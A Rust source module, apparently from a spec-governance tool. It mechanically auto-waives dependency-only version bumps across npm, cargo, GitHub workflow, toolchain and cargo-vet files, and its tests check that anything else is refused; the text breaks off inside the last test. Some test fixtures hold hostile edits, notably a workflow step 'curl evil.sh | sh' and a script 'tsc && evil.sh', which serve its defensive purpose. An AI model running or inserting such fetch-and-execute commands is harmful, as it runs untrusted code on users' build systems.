//! Mechanical dependency-only auto-waiver (spec 005 §3.5 amendment,
//! 2026-06-11; extended to the cargo and workflow ecosystems by spec 027).
//!
//! Dependabot-class PRs change only version pins, but a manifest claimed by a
//! spec fires the coupling gate, and a bot cannot edit specs or PR bodies.
//! Path-level bypass is the wrong tool: it would exempt the whole manifest,
//! including the spec-binding metadata the gate exists to protect. The
//! mechanical rule instead compares the **parsed** base and head of each
//! changed file: the two documents must be semantically identical everywhere
//! except the dependency version pins of that file's ecosystem. Three classes
//! are understood, each with a fail-closed checker:
//!
//! - `package.json` (npm): version strings inside the standard dependency
//!   tables (`dependency_only_change`).
//! - `Cargo.toml` (cargo): the version specifier of an existing dependency, as
//!   a bare string or a table's `version` field (`cargo_dependency_only_change`).
//! - `.github/workflows/*.yml` (GitHub Actions): the `@ref` of a `uses:` action
//!   reference, same `owner/action` (`workflow_dependency_only_change`).
//!
//! Spec 214 adds three pin files, on the same terms. Each carries one pin
//! whose move is a version move and nothing else:
//!
//! - `rust-toolchain.toml`: `[toolchain] channel`
//!   (`toolchain_channel_only_change`).
//! - `spec-spine.toml`: `[meta] required_version`
//!   (`engine_pin_only_change`).
//! - `supply-chain/config.toml` (cargo-vet): the `version` of an existing
//!   exemption, criteria unchanged (`vet_exemption_versions_only_change`).
//!
//! Anything else (a new or removed dependency, a `scripts` / `run:` / `with:`
//! edit, a spec-metadata edit, a feature-flag change, an added step or table,
//! a non-parseable document) refuses the auto-waiver, fail-closed.
//!
//! Like everything in core, this is pure: the CLI resolves the merge-base,
//! fetches both file versions via `git show`, and hands the contents in. The
//! paired freshness half (a dependency bump must not stale the committed
//! index) lives in spec 004 §3.5's governance-projection hashing
//! (`manifest.rs::npm_hash_projection` / `cargo_hash_projection`).

use spec_spine_types::yaml::YamlValue;

use crate::couple::Waiver;

/// The `package.json` tables whose **values** (version strings) may change
/// under the auto-waiver. Key sets must be identical on both sides.
pub const DEPENDENCY_TABLES: &[&str] = &[
    "dependencies",
    "devDependencies",
    "optionalDependencies",
    "peerDependencies",
];

/// The `Cargo.toml` tables whose dependency **version** specifiers may change
/// under the auto-waiver. Recognized wherever cargo places them: at the top
/// level, under `[workspace]`, and under each `[target.<cfg>]`.
pub const CARGO_DEPENDENCY_TABLES: &[&str] =
    &["dependencies", "dev-dependencies", "build-dependencies"];

/// One changed file with both sides of its content. `None` = the file is
/// absent on that side (created or deleted): never dependency-only.
#[derive(Clone, Debug)]
pub struct FileContents {
    pub path: String,
    pub base: Option<String>,
    pub head: Option<String>,
}

/// The mechanical verdict over a whole diff: `Some(Waiver)` iff **every** entry
/// is a recognized dependency manifest whose base→head change is confined to
/// dependency version pins. An empty slice yields `None`: there is nothing to
/// waive.
pub fn dependency_only_waiver(files: &[FileContents]) -> Option<Waiver> {
    if files.is_empty() {
        return None;
    }
    for f in files {
        let (Some(base), Some(head)) = (&f.base, &f.head) else {
            return None; // created or deleted manifest, not a version bump
        };
        let ok = if is_package_json(&f.path) {
            dependency_only_change(base, head)
        } else if is_cargo_toml(&f.path) {
            cargo_dependency_only_change(base, head)
        } else if is_workflow_yaml(&f.path) {
            workflow_dependency_only_change(base, head)
        } else if is_rust_toolchain(&f.path) {
            toolchain_channel_only_change(base, head)
        } else if is_engine_config(&f.path) {
            engine_pin_only_change(base, head)
        } else if is_vet_config(&f.path) {
            vet_exemption_versions_only_change(base, head)
        } else {
            false // not a recognized dependency manifest
        };
        if !ok {
            return None;
        }
    }
    Some(Waiver {
        reason: format!(
            "dependency-only diff (mechanical auto-waiver): version pins only, \
             across {} manifest file(s) (package.json / Cargo.toml dependency \
             tables, workflow `uses:` action refs, the toolchain channel, the \
             engine pin, cargo-vet exemption versions)",
            files.len()
        ),
    })
}

/// `path` is a manifest class the mechanical auto-waiver understands.
pub fn is_dependency_manifest(path: &str) -> bool {
    is_package_json(path)
        || is_cargo_toml(path)
        || is_workflow_yaml(path)
        || is_rust_toolchain(path)
        || is_engine_config(path)
        || is_vet_config(path)
}

// ===== npm: package.json =====

/// `path` names a `package.json` manifest (any directory).
pub fn is_package_json(path: &str) -> bool {
    path == "package.json" || path.ends_with("/package.json")
}

/// True iff `base` and `head` parse as JSON objects that are **equal
/// everywhere except version strings inside [`DEPENDENCY_TABLES`]**:
///
/// - every non-table key: present in both with exactly equal values;
/// - every table: present on both sides (or neither), an object on both,
///   with identical key sets; per-key values may differ only when both
///   sides are strings.
///
/// Parse failure or a non-object document is `false` (fail-closed). A
/// formatting-only change (semantically equal documents) is `true`: it
/// alters no governed fact.
pub fn dependency_only_change(base: &str, head: &str) -> bool {
    use serde_json::Value;

    let (Ok(Value::Object(base)), Ok(Value::Object(head))) = (
        serde_json::from_str::<Value>(base),
        serde_json::from_str::<Value>(head),
    ) else {
        return false;
    };

    let keys: std::collections::BTreeSet<&String> = base.keys().chain(head.keys()).collect();
    for key in keys {
        let is_table = DEPENDENCY_TABLES.contains(&key.as_str());
        match (base.get(key), head.get(key)) {
            (Some(b), Some(h)) if is_table => {
                let (Value::Object(b), Value::Object(h)) = (b, h) else {
                    return false;
                };
                if b.keys().ne(h.keys()) {
                    return false; // package added or removed
                }
                for (name, bv) in b {
                    let hv = &h[name];
                    if bv != hv && !(bv.is_string() && hv.is_string()) {
                        return false;
                    }
                }
            }
            (Some(b), Some(h)) => {
                if b != h {
                    return false;
                }
            }
            // A key (table or not) present on only one side.
            _ => return false,
        }
    }
    true
}

// ===== cargo: Cargo.toml =====

/// `path` names a `Cargo.toml` manifest (any directory).
pub fn is_cargo_toml(path: &str) -> bool {
    path == "Cargo.toml" || path.ends_with("/Cargo.toml")
}

/// True iff `base` and `head` parse as TOML documents equal everywhere except
/// the **version specifiers of existing dependencies**. A dependency table is
/// recognized by key name ([`CARGO_DEPENDENCY_TABLES`]) at any depth, so this
/// covers top-level `[dependencies]`, `[workspace.dependencies]`, and
/// `[target.<cfg>.dependencies]` alike. Inside a dependency table the package
/// key sets must match; each entry is either a bare version string on both
/// sides (which may differ) or a table on both sides with an identical field
/// set where only `version` may differ (both sides strings). Any add/remove of
/// a dependency, a shape flip (string ↔ table), a feature / git / path / rename
/// edit, or any change outside a dependency table refuses the waiver.
///
/// Parse failure or a non-table document is `false` (fail-closed). A
/// formatting-only change is `true`: it alters no governed fact.
pub fn cargo_dependency_only_change(base: &str, head: &str) -> bool {
    let (Ok(base), Ok(head)) = (
        toml::from_str::<toml::Value>(base),
        toml::from_str::<toml::Value>(head),
    ) else {
        return false;
    };
    if !matches!(
        (&base, &head),
        (toml::Value::Table(_), toml::Value::Table(_))
    ) {
        return false; // a Cargo.toml is a table document
    }
    cargo_value_eq_except_versions(&base, &head)
}

/// Structural equality over two TOML values, treating any table entry whose
/// key is a [`CARGO_DEPENDENCY_TABLES`] name as a dependency table (compared by
/// [`cargo_dep_table_versions_only`]) rather than requiring exact equality.
fn cargo_value_eq_except_versions(base: &toml::Value, head: &toml::Value) -> bool {
    use toml::Value::{Array, Table};
    match (base, head) {
        (Table(b), Table(h)) => {
            if b.len() != h.len() {
                return false; // a key (a table or field) added or removed
            }
            for (key, bv) in b {
                let Some(hv) = h.get(key) else {
                    return false;
                };
                if CARGO_DEPENDENCY_TABLES.contains(&key.as_str()) {
                    let (Table(bt), Table(ht)) = (bv, hv) else {
                        return false;
                    };
                    if !cargo_dep_table_versions_only(bt, ht) {
                        return false;
                    }
                } else if !cargo_value_eq_except_versions(bv, hv) {
                    return false;
                }
            }
            true
        }
        (Array(b), Array(h)) => {
            b.len() == h.len()
                && b.iter()
                    .zip(h)
                    .all(|(bv, hv)| cargo_value_eq_except_versions(bv, hv))
        }
        (b, h) => b == h,
    }
}

/// Two cargo dependency tables that differ only in dependency versions:
/// identical package key sets; each entry a string on both sides (may differ),
/// or a table on both sides with an identical field set where only `version`
/// differs (both string).
fn cargo_dep_table_versions_only(base: &toml::Table, head: &toml::Table) -> bool {
    use toml::Value::{String as TStr, Table};
    if base.len() != head.len() {
        return false; // dependency added or removed
    }
    for (name, bv) in base {
        let Some(hv) = head.get(name) else {
            return false;
        };
        match (bv, hv) {
            (TStr(_), TStr(_)) => {} // bare version requirement; may differ
            (Table(bt), Table(ht)) => {
                if bt.len() != ht.len() {
                    return false; // a field (feature, optional, ...) added or removed
                }
                for (field, bfv) in bt {
                    let Some(hfv) = ht.get(field) else {
                        return false;
                    };
                    if field == "version" {
                        // Only version may differ, and only string→string.
                        if bfv != hfv && !(bfv.is_str() && hfv.is_str()) {
                            return false;
                        }
                    } else if bfv != hfv {
                        return false; // features / git / path / optional / ...
                    }
                }
            }
            _ => return false, // shape flip (string ↔ table)
        }
    }
    true
}

// ===== GitHub Actions: .github/workflows/*.yml =====

/// `path` names a workflow file under `.github/workflows/` (any depth).
pub fn is_workflow_yaml(path: &str) -> bool {
    let in_workflows =
        path.starts_with(".github/workflows/") || path.contains("/.github/workflows/");
    in_workflows && (path.ends_with(".yml") || path.ends_with(".yaml"))
}

/// True iff `base` and `head` parse as YAML equal everywhere except the `@ref`
/// of `uses:` action references (same `owner/action`, a differing pinned ref).
/// Any other change (a new/removed step or job, a `with:` / `run:` / `env:`
/// edit, an added key, an unpinned action) refuses the waiver, fail-closed.
///
/// YAML comments (where a SHA-pinned action records its human version) are
/// dropped by the parser on both sides, so comment-only churn is invisible and
/// harmless. Parse failure is `false` (fail-closed).
pub fn workflow_dependency_only_change(base: &str, head: &str) -> bool {
    let (Ok(base), Ok(head)) = (
        spec_spine_types::yaml::parse(base),
        spec_spine_types::yaml::parse(head),
    ) else {
        return false;
    };
    yaml_eq_except_uses_ref(&base, &head)
}

/// Structural equality over two YAML values, allowing only the `@ref` of a
/// `uses:` scalar to differ (via [`uses_ref_only_differs`]).
fn yaml_eq_except_uses_ref(base: &YamlValue, head: &YamlValue) -> bool {
    use YamlValue::{Mapping, Sequence};
    match (base, head) {
        (Mapping(b), Mapping(h)) => {
            if b.len() != h.len() {
                return false; // a key added or removed
            }
            for (k, bv) in b {
                let Some((_, hv)) = h.iter().find(|(hk, _)| hk == k) else {
                    return false;
                };
                if k.as_str() == Some("uses") {
                    if !uses_ref_only_differs(bv, hv) {
                        return false;
                    }
                } else if !yaml_eq_except_uses_ref(bv, hv) {
                    return false;
                }
            }
            true
        }
        (Sequence(b), Sequence(h)) => {
            b.len() == h.len()
                && b.iter()
                    .zip(h)
                    .all(|(bv, hv)| yaml_eq_except_uses_ref(bv, hv))
        }
        (b, h) => b == h,
    }
}

/// A `uses:` scalar changed only in its pinned version ref: both are strings of
/// the form `owner/action@ref` with an identical, non-empty `owner/action` and
/// both pinned (both contain `@`); the ref after `@` may differ. A pin added or
/// removed, a changed action path, or a non-string value refuses.
fn uses_ref_only_differs(base: &YamlValue, head: &YamlValue) -> bool {
    let (Some(b), Some(h)) = (base.as_str(), head.as_str()) else {
        return base == head; // non-string `uses`: require exact equality
    };
    match (b.split_once('@'), h.split_once('@')) {
        (Some((ba, _)), Some((ha, _))) => !ba.is_empty() && ba == ha,
        (None, None) => b == h, // both unpinned / local; must be identical
        _ => false,             // a pin added or removed
    }
}

// ===== pin files (spec 214) =====

/// `path` names a `rust-toolchain.toml` (any directory). The legacy
/// extensionless `rust-toolchain` file is not recognized: it is not TOML in
/// its common form, and a file this cannot parse is never waived.
pub fn is_rust_toolchain(path: &str) -> bool {
    path == "rust-toolchain.toml" || path.ends_with("/rust-toolchain.toml")
}

/// `path` names the engine's own configuration file (any directory).
pub fn is_engine_config(path: &str) -> bool {
    path == "spec-spine.toml" || path.ends_with("/spec-spine.toml")
}

/// `path` names a cargo-vet configuration under its default store directory.
/// `imports.lock` and `audits.toml` are deliberately not recognized (spec 214
/// D-2): each holds trust statements, and nothing here can tell a refreshed
/// record from an authored one.
pub fn is_vet_config(path: &str) -> bool {
    path == "supply-chain/config.toml" || path.ends_with("/supply-chain/config.toml")
}

/// True iff the two documents are equal everywhere except
/// `[toolchain] channel`, a string on both sides. A component, target or
/// profile edit, or a channel added or removed, refuses.
pub fn toolchain_channel_only_change(base: &str, head: &str) -> bool {
    toml_eq_except_pins(base, head, &|path| path == ["toolchain", "channel"])
}

/// True iff the two documents are equal everywhere except
/// `[meta] required_version`, a string on both sides. Every other key of the
/// configuration decides what the gate governs, so every other edit refuses,
/// and so does a pin added or removed.
pub fn engine_pin_only_change(base: &str, head: &str) -> bool {
    toml_eq_except_pins(base, head, &|path| path == ["meta", "required_version"])
}

/// True iff the two documents are equal everywhere except the `version` of
/// exemptions that exist on both sides: the same crates, the same number of
/// entries per crate in the same order, and every other field (`criteria`,
/// `suggest`, `notes`) unchanged. An exemption added or removed, a criteria
/// change, and any edit to an import, a policy or the `[cargo-vet]` table
/// refuse.
pub fn vet_exemption_versions_only_change(base: &str, head: &str) -> bool {
    toml_eq_except_pins(base, head, &|path| {
        matches!(path, ["exemptions", _, ARRAY_ITEM, "version"])
    })
}

/// The path segment standing for "any element" of a TOML array.
const ARRAY_ITEM: &str = "[]";

/// Parse both sides as TOML table documents and compare them structurally,
/// letting only the string values at paths `is_pin` accepts differ.
/// Fail-closed on a parse error or a non-table document. A formatting-only or
/// comment-only change is `true`: it alters no governed fact.
fn toml_eq_except_pins(base: &str, head: &str, is_pin: &dyn Fn(&[&str]) -> bool) -> bool {
    let (Ok(base), Ok(head)) = (
        toml::from_str::<toml::Value>(base),
        toml::from_str::<toml::Value>(head),
    ) else {
        return false;
    };
    if !matches!(
        (&base, &head),
        (toml::Value::Table(_), toml::Value::Table(_))
    ) {
        return false;
    }
    toml_value_eq_except_pins(&base, &head, &mut Vec::new(), is_pin)
}

fn toml_value_eq_except_pins<'a>(
    base: &'a toml::Value,
    head: &toml::Value,
    path: &mut Vec<&'a str>,
    is_pin: &dyn Fn(&[&str]) -> bool,
) -> bool {
    use toml::Value::{Array, Table};
    match (base, head) {
        (Table(b), Table(h)) => {
            if b.len() != h.len() {
                return false; // a key added or removed
            }
            for (key, bv) in b {
                let Some(hv) = h.get(key) else {
                    return false;
                };
                path.push(key.as_str());
                let ok = toml_value_eq_except_pins(bv, hv, path, is_pin);
                path.pop();
                if !ok {
                    return false;
                }
            }
            true
        }
        (Array(b), Array(h)) => {
            if b.len() != h.len() {
                return false; // an element added or removed
            }
            path.push(ARRAY_ITEM);
            let ok = b
                .iter()
                .zip(h)
                .all(|(bv, hv)| toml_value_eq_except_pins(bv, hv, path, is_pin));
            path.pop();
            ok
        }
        // A pin may differ, and only string to string.
        (b, h) => b == h || (is_pin(path) && b.is_str() && h.is_str()),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    // ===== spec 060 3.2: the projection and this waiver state one rule =====

    /// The shared matrix. Each row is a base/head workflow pair and whether
    /// spec 027's waiver clears it.
    ///
    /// Spec 060 3.2 requires the two mechanisms to agree, and requires it to
    /// be asserted over a shared matrix rather than assumed from the two
    /// implementations looking similar. The failure it prevents is the one the
    /// gate is worst at surfacing: a bump that self-clears the coupling gate
    /// while still staling the ledger is precisely the wall spec 060 removes,
    /// and it would return the moment the two rules drifted apart.
    const WF_BASE: &str = "name: CI\njobs:\n  b:\n    runs-on: ubuntu-latest\n    \
                           steps:\n      - uses: actions/checkout@v4\n      \
                           - uses: local/act\n      - run: cargo test\n";

    fn wf_cases() -> Vec<(&'static str, String, bool)> {
        vec![
            (
                "a tag bump",
                WF_BASE.replace("checkout@v4", "checkout@v5"),
                true,
            ),
            (
                "a SHA-pin bump",
                WF_BASE.replace("checkout@v4", "checkout@8f152de4"),
                true,
            ),
            ("no change at all", WF_BASE.to_string(), true),
            (
                "a changed action path",
                WF_BASE.replace("actions/checkout@v4", "attacker/checkout@v4"),
                false,
            ),
            (
                "an unpinned action",
                WF_BASE.replace("actions/checkout@v4", "actions/checkout"),
                false,
            ),
            (
                "a newly pinned action",
                WF_BASE.replace("local/act", "local/act@v1"),
                false,
            ),
            (
                "a run edit",
                WF_BASE.replace("cargo test", "cargo bench"),
                false,
            ),
            (
                "an added step",
                WF_BASE.replace(
                    "      - run: cargo test",
                    "      - run: echo x\n      - run: cargo test",
                ),
                false,
            ),
            (
                "an added key",
                WF_BASE.replace("name: CI", "name: CI\non: [push]"),
                false,
            ),
        ]
    }

    /// Both directions: a waived change leaves the projection alone, and a
    /// change to the projection refuses the waiver. Spec 060 3.2 requires only
    /// the first, but the two rules were written to agree case for case (the
    /// empty-action-path form `@v1` is preserved verbatim by the projection
    /// exactly because `uses_ref_only_differs` refuses it), so the stronger
    /// assertion is the one that would actually catch a drift.
    #[test]
    fn the_projection_and_the_workflow_waiver_agree() {
        use crate::manifest::workflow_hash_projection as proj;
        let base_proj = proj(WF_BASE).expect("the base fixture parses");
        for (label, head, waived) in wf_cases() {
            assert_eq!(
                workflow_dependency_only_change(WF_BASE, &head),
                waived,
                "{label}: the waiver disagrees with the matrix"
            );
            let head_proj = proj(&head).expect("the head fixture parses");
            assert_eq!(
                base_proj == head_proj,
                waived,
                "{label}: waived={waived} but projection-unchanged={}",
                base_proj == head_proj
            );
        }
    }

    /// The one case where the two are permitted to differ, pinned so a later
    /// reader does not mistake it for a defect: a `uses:` with an empty action
    /// path has nothing to preserve, so the projection leaves it verbatim and
    /// the waiver refuses it. Both are fail-closed, and the ledger stales.
    #[test]
    fn an_empty_action_path_is_refused_by_both() {
        use crate::manifest::workflow_hash_projection as proj;
        // Quoted: `@` opens a reserved indicator in YAML, so the bare form is
        // not a parseable document at all (where both mechanisms also agree,
        // by failing closed).
        let base = WF_BASE.replace("actions/checkout@v4", "\"@v4\"");
        let head = WF_BASE.replace("actions/checkout@v4", "\"@v5\"");
        assert!(!workflow_dependency_only_change(&base, &head));
        assert_ne!(proj(&base).unwrap(), proj(&head).unwrap());
    }

    fn fc(path: &str, base: &str, head: &str) -> FileContents {
        FileContents {
            path: path.to_string(),
            base: Some(base.to_string()),
            head: Some(head.to_string()),
        }
    }

    // ===== npm =====

    const BASE: &str = r#"{
        "name": "app",
        "version": "1.0.0",
        "scripts": { "build": "tsc" },
        "spec-spine": { "spec": "014-api" },
        "dependencies": { "express": "^4.18.0", "zod": "3.22.0" },
        "devDependencies": { "vitest": "1.0.0" }
    }"#;

    #[test]
    fn version_bump_is_dependency_only() {
        let head = BASE
            .replace("3.22.0", "3.23.1")
            .replace("1.0.0\" }", "1.2.0\" }");
        assert!(dependency_only_change(BASE, &head));
    }

    #[test]
    fn added_package_is_not() {
        let head = BASE.replace(
            r#""zod": "3.22.0""#,
            r#""zod": "3.22.0", "left-pad": "1.0.0""#,
        );
        assert!(!dependency_only_change(BASE, &head));
    }

    #[test]
    fn removed_package_is_not() {
        let head = BASE.replace(r#", "zod": "3.22.0""#, "");
        assert!(!dependency_only_change(BASE, &head));
    }

    #[test]
    fn script_edit_is_not() {
        let head = BASE.replace(r#""build": "tsc""#, r#""build": "tsc && evil.sh""#);
        assert!(!dependency_only_change(BASE, &head));
    }

    #[test]
    fn spec_metadata_edit_is_not() {
        let head = BASE.replace("014-api", "999-other");
        assert!(!dependency_only_change(BASE, &head));
    }

    #[test]
    fn package_own_version_edit_is_not() {
        let head = BASE.replace(r#""version": "1.0.0""#, r#""version": "2.0.0""#);
        assert!(!dependency_only_change(BASE, &head));
    }

    #[test]
    fn new_table_is_not() {
        let head = BASE.replace(
            r#""devDependencies""#,
            r#""peerDependencies": { "react": "18" }, "devDependencies""#,
        );
        assert!(!dependency_only_change(BASE, &head));
    }

    #[test]
    fn reformat_only_is_dependency_only() {
        let head =
            serde_json::to_string_pretty(&serde_json::from_str::<serde_json::Value>(BASE).unwrap())
                .unwrap();
        assert!(dependency_only_change(BASE, &head));
    }

    #[test]
    fn unparseable_is_not() {
        assert!(!dependency_only_change(BASE, "{ not json"));
        assert!(!dependency_only_change("[]", "[]")); // non-object
    }

    // ===== cargo =====

    const CARGO: &str = r#"
[package]
name = "crate-a"
version = "0.1.0"
edition = "2024"

[package.metadata.spec-spine]
spec = "014-api"

[lib]
proc-macro = false

[features]
default = ["std"]
std = []

[dependencies]
serde = "1.0.0"
serde_json = { version = "1.0", features = ["preserve_order"] }

[dev-dependencies]
tempfile = "3"

[workspace.dependencies]
shared = "2.1"
"#;

    #[test]
    fn cargo_bare_and_table_version_bump_is_dependency_only() {
        let head = CARGO
            .replace(r#"serde = "1.0.0""#, r#"serde = "1.0.5""#)
            .replace(
                r#"version = "1.0", features"#,
                r#"version = "1.0.9", features"#,
            )
            .replace(r#"shared = "2.1""#, r#"shared = "2.4""#);
        assert!(cargo_dependency_only_change(CARGO, &head));
    }

    #[test]
    fn cargo_added_dependency_is_not() {
        let head = CARGO.replace(r#"serde = "1.0.0""#, "serde = \"1.0.0\"\nregex = \"1\"");
        assert!(!cargo_dependency_only_change(CARGO, &head));
    }

    #[test]
    fn cargo_removed_dependency_is_not() {
        let head = CARGO.replace("tempfile = \"3\"", "");
        assert!(!cargo_dependency_only_change(CARGO, &head));
    }

    #[test]
    fn cargo_feature_edit_is_not() {
        let head = CARGO.replace(
            r#"features = ["preserve_order"]"#,
            r#"features = ["arbitrary_precision"]"#,
        );
        assert!(!cargo_dependency_only_change(CARGO, &head));
    }

    #[test]
    fn cargo_package_version_edit_is_not() {
        let head = CARGO.replace(r#"version = "0.1.0""#, r#"version = "0.2.0""#);
        assert!(!cargo_dependency_only_change(CARGO, &head));
    }

    #[test]
    fn cargo_spec_metadata_edit_is_not() {
        let head = CARGO.replace("014-api", "999-other");
        assert!(!cargo_dependency_only_change(CARGO, &head));
    }

    #[test]
    fn cargo_shape_flip_is_not() {
        // A bare string becoming a table (adding features) is not a pure bump.
        let head = CARGO.replace(
            r#"serde = "1.0.0""#,
            r#"serde = { version = "1.0.0", features = ["derive"] }"#,
        );
        assert!(!cargo_dependency_only_change(CARGO, &head));
    }

    #[test]
    fn cargo_added_feature_table_is_not() {
        let head = CARGO.replace(
            "[dependencies]",
            "[build-dependencies]\ncc = \"1\"\n\n[dependencies]",
        );
        assert!(!cargo_dependency_only_change(CARGO, &head));
    }

    #[test]
    fn cargo_reformat_only_is_dependency_only() {
        let head = CARGO.replace(r#"serde = "1.0.0""#, "serde   =   \"1.0.0\"");
        assert!(cargo_dependency_only_change(CARGO, &head));
    }

    #[test]
    fn cargo_unparseable_is_not() {
        assert!(!cargo_dependency_only_change(CARGO, "not = = toml"));
        assert!(!cargo_dependency_only_change("[[a]]\nx=1", "[[a]]\nx=2")); // array-of-tables top level is still a table doc; value change refused
    }

    // ===== workflow =====

    const WF: &str = r#"
name: CI
on: [push]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: 20
      - run: cargo test
"#;

    #[test]
    fn workflow_uses_ref_bump_is_dependency_only() {
        let head = WF
            .replace("actions/checkout@v4", "actions/checkout@v5")
            .replace("actions/setup-node@v4", "actions/setup-node@v6");
        assert!(workflow_dependency_only_change(WF, &head));
    }

    #[test]
    fn workflow_sha_pin_bump_is_dependency_only() {
        let base = "jobs:\n  b:\n    steps:\n      - uses: actions/checkout@abc123 # v4.1.0\n";
        let head = "jobs:\n  b:\n    steps:\n      - uses: actions/checkout@def456 # v5.0.0\n";
        assert!(workflow_dependency_only_change(base, head));
    }

    #[test]
    fn workflow_with_edit_is_not() {
        let head = WF.replace("node-version: 20", "node-version: 22");
        assert!(!workflow_dependency_only_change(WF, &head));
    }

    #[test]
    fn workflow_run_edit_is_not() {
        let head = WF.replace("cargo test", "curl evil.sh | sh");
        assert!(!workflow_dependency_only_change(WF, &head));
    }

    #[test]
    fn workflow_added_step_is_not() {
        let head = WF.replace(
            "      - run: cargo test",
            "      - run: cargo test\n      - run: cargo build",
        );
        assert!(!workflow_dependency_only_change(WF, &head));
    }

    #[test]
    fn workflow_changed_action_path_is_not() {
        let head = WF.replace("actions/checkout@v4", "evil/checkout@v4");
        assert!(!workflow_dependency_only_change(WF, &head));
    }

    #[test]
    fn workflow_unpin_is_not() {
        let head = WF.replace("actions/checkout@v4", "actions/checkout");
        assert!(!workflow_dependency_only_change(WF, &head));
    }

    #[test]
    fn workflow_unparseable_is_not() {
        assert!(!workflow_dependency_only_change(WF, "key: [unbalanced"));
    }

    // ===== spec 214: pin files =====

    const TOOLCHAIN: &str =
        "[toolchain]\nchannel = \"1.92.0\"\ncomponents = [\"rustfmt\", \"clippy\"]\n";

    #[test]
    fn toolchain_channel_move_is_pin_only() {
        let head = TOOLCHAIN.replace("1.92.0", "1.100.1");
        assert!(toolchain_channel_only_change(TOOLCHAIN, &head));
        assert!(toolchain_channel_only_change(TOOLCHAIN, TOOLCHAIN));
        // A comment is not a governed fact.
        let commented = format!("# pinned\n{head}");
        assert!(toolchain_channel_only_change(TOOLCHAIN, &commented));
    }

    #[test]
    fn toolchain_other_edits_are_not() {
        for (what, head) in [
            (
                "a component added",
                TOOLCHAIN.replace("\"clippy\"", "\"clippy\", \"miri\""),
            ),
            ("a component changed", TOOLCHAIN.replace("clippy", "miri")),
            (
                "a target added",
                format!("{TOOLCHAIN}targets = [\"wasm32-unknown-unknown\"]\n"),
            ),
            (
                "a profile added",
                format!("{TOOLCHAIN}profile = \"minimal\"\n"),
            ),
            (
                "the channel removed",
                TOOLCHAIN.replace("channel = \"1.92.0\"\n", ""),
            ),
            (
                "a channel that is not a string",
                TOOLCHAIN.replace("\"1.92.0\"", "1"),
            ),
            ("an unparseable document", "[toolchain\n".to_string()),
        ] {
            assert!(!toolchain_channel_only_change(TOOLCHAIN, &head), "{what}");
        }
        // A channel introduced where there was none is not a move.
        assert!(!toolchain_channel_only_change(
            "[toolchain]\ncomponents = []\n",
            "[toolchain]\ncomponents = []\nchannel = \"1.92.0\"\n"
        ));
    }

    const ENGINE: &str = "[meta]\nrequired_version = \"=0.32.0\"\n\n[coupling]\nrequire_ownership = true\nbypass_prefixes = [\"**/README.md\"]\n";

    #[test]
    fn engine_pin_move_is_pin_only() {
        assert!(engine_pin_only_change(
            ENGINE,
            &ENGINE.replace("=0.32.0", "=0.33.0")
        ));
        assert!(engine_pin_only_change(ENGINE, ENGINE));
        let commented = format!("# pinned\n{ENGINE}");
        assert!(engine_pin_only_change(ENGINE, &commented));
    }

    #[test]
    fn engine_config_other_edits_are_not() {
        for (what, head) in [
            (
                "the ratchet turned off",
                ENGINE.replace("require_ownership = true", "require_ownership = false"),
            ),
            (
                "a bypass added",
                ENGINE.replace("[\"**/README.md\"]", "[\"**/README.md\", \"src/\"]"),
            ),
            (
                "a bypass changed",
                ENGINE.replace("**/README.md", "**/*.rs"),
            ),
            (
                "the pin removed",
                ENGINE.replace("required_version = \"=0.32.0\"\n", ""),
            ),
            (
                "a key added",
                format!("{ENGINE}auto_waive_dependency_only = true\n"),
            ),
            (
                "a pin move with another edit",
                ENGINE
                    .replace("=0.32.0", "=0.33.0")
                    .replace("true", "false"),
            ),
        ] {
            assert!(!engine_pin_only_change(ENGINE, &head), "{what}");
        }
        // A pin introduced where there was none is not a move.
        assert!(!engine_pin_only_change(
            "[coupling]\n",
            "[meta]\nrequired_version = \"=0.32.0\"\n[coupling]\n"
        ));
    }

    const VET: &str = r#"[cargo-vet]
version = "0.10"

[imports.mozilla]
url = "https://example.invalid/mozilla/audits.toml"

[policy.own-crate]
audit-as-crates-io = false

[[exemptions.clap]]
version = "4.6.7"
criteria = "safe-to-deploy"

[[exemptions.syn]]
version = "2.0.100"
criteria = "safe-to-deploy"

[[exemptions.syn]]
version = "3.0.4"
criteria = "safe-to-run"
"#;

    #[test]
    fn vet_exemption_version_move_is_pin_only() {
        let head = VET.replace("4.6.7", "4.6.9").replace("3.0.4", "3.0.10");
        assert!(vet_exemption_versions_only_change(VET, &head));
        assert!(vet_exemption_versions_only_change(VET, VET));
        let commented = format!("# audited\n{head}");
        assert!(vet_exemption_versions_only_change(VET, &commented));
    }

    #[test]
    fn vet_other_edits_are_not() {
        let added = format!(
            "{VET}\n[[exemptions.quote]]\nversion = \"1.0.47\"\ncriteria = \"safe-to-deploy\"\n"
        );
        let second = format!(
            "{VET}\n[[exemptions.clap]]\nversion = \"5.0.0\"\ncriteria = \"safe-to-deploy\"\n"
        );
        for (what, head) in [
            ("an exemption for a new crate", added),
            ("a second exemption for a crate", second),
            (
                "an exemption removed",
                VET.replace(
                    "[[exemptions.clap]]\nversion = \"4.6.7\"\ncriteria = \"safe-to-deploy\"\n",
                    "",
                ),
            ),
            (
                "criteria raised",
                VET.replace(
                    "criteria = \"safe-to-run\"",
                    "criteria = \"safe-to-deploy\"",
                ),
            ),
            (
                "criteria changed with a version",
                VET.replace("3.0.4", "3.0.10")
                    .replace("safe-to-run", "safe-to-deploy"),
            ),
            (
                "an import url changed",
                VET.replace("example.invalid/mozilla", "example.invalid/other"),
            ),
            (
                "an import added",
                VET.replace(
                    "[policy.own-crate]",
                    "[imports.x]\nurl = \"https://example.invalid/x\"\n\n[policy.own-crate]",
                ),
            ),
            (
                "a policy changed",
                VET.replace("audit-as-crates-io = false", "audit-as-crates-io = true"),
            ),
            (
                "the cargo-vet version changed",
                VET.replace("\"0.10\"", "\"0.11\""),
            ),
            (
                "a field added to an exemption",
                VET.replace(
                    "criteria = \"safe-to-run\"",
                    "criteria = \"safe-to-run\"\nsuggest = false",
                ),
            ),
        ] {
            assert!(!vet_exemption_versions_only_change(VET, &head), "{what}");
        }
    }

    #[test]
    fn pin_file_path_shapes() {
        assert!(is_rust_toolchain("rust-toolchain.toml"));
        assert!(is_rust_toolchain("tools/rust-toolchain.toml"));
        assert!(!is_rust_toolchain("rust-toolchain"));
        assert!(!is_rust_toolchain("my-rust-toolchain.toml"));

        assert!(is_engine_config("spec-spine.toml"));
        assert!(is_engine_config("sub/spec-spine.toml"));
        assert!(!is_engine_config("not-spec-spine.toml"));

        assert!(is_vet_config("supply-chain/config.toml"));
